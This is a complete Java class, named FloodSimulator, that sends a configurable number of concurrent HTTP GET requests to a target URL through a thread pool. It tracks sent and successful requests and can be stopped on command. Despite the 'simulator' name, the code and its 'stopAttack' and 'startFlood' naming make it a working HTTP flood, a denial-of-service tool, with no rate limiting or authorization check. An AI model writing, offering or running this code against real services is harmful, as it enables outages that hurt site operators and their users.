import java.net.*;
import java.io.*;
import java.util.concurrent.*;
import java.util.concurrent.atomic.AtomicInteger;

public class FloodSimulator {
    private ExecutorService executor;
    private volatile boolean stopAttack = false;
    private AtomicInteger sentCount = new AtomicInteger(0);
    private AtomicInteger successCount = new AtomicInteger(0);

    public interface FloodListener {
        void onUpdate(int sent,int success,String message);
        void onComplete();
    }

    public void startFlood(String target,int threads,int totalRequests,FloodListener listener){
        stopAttack=false;
        executor=Executors.newFixedThreadPool(threads);

        for(int i=0;i<totalRequests;i++){
            executor.execute(()->{
                if(!stopAttack) sendRequest(target,listener);
            });
        }
        executor.shutdown();
    }

    public void stopFlood(){
        stopAttack=true;
        if(executor!=null) executor.shutdownNow();
    }

    private void sendRequest(String target,FloodListener listener){
        try{
            URL url=new URL(target);
            HttpURLConnection con=(HttpURLConnection)url.openConnection();
            con.setRequestMethod("GET");
            int code=con.getResponseCode();

            int sent=sentCount.incrementAndGet();
            if(code==200) successCount.incrementAndGet();

            if(listener!=null)
                listener.onUpdate(sent,successCount.get(),"Response: "+code);

        }catch(Exception e){
            int sent=sentCount.incrementAndGet();
            if(listener!=null)
                listener.onUpdate(sent,successCount.get(),"Failed");
        }
    }
}
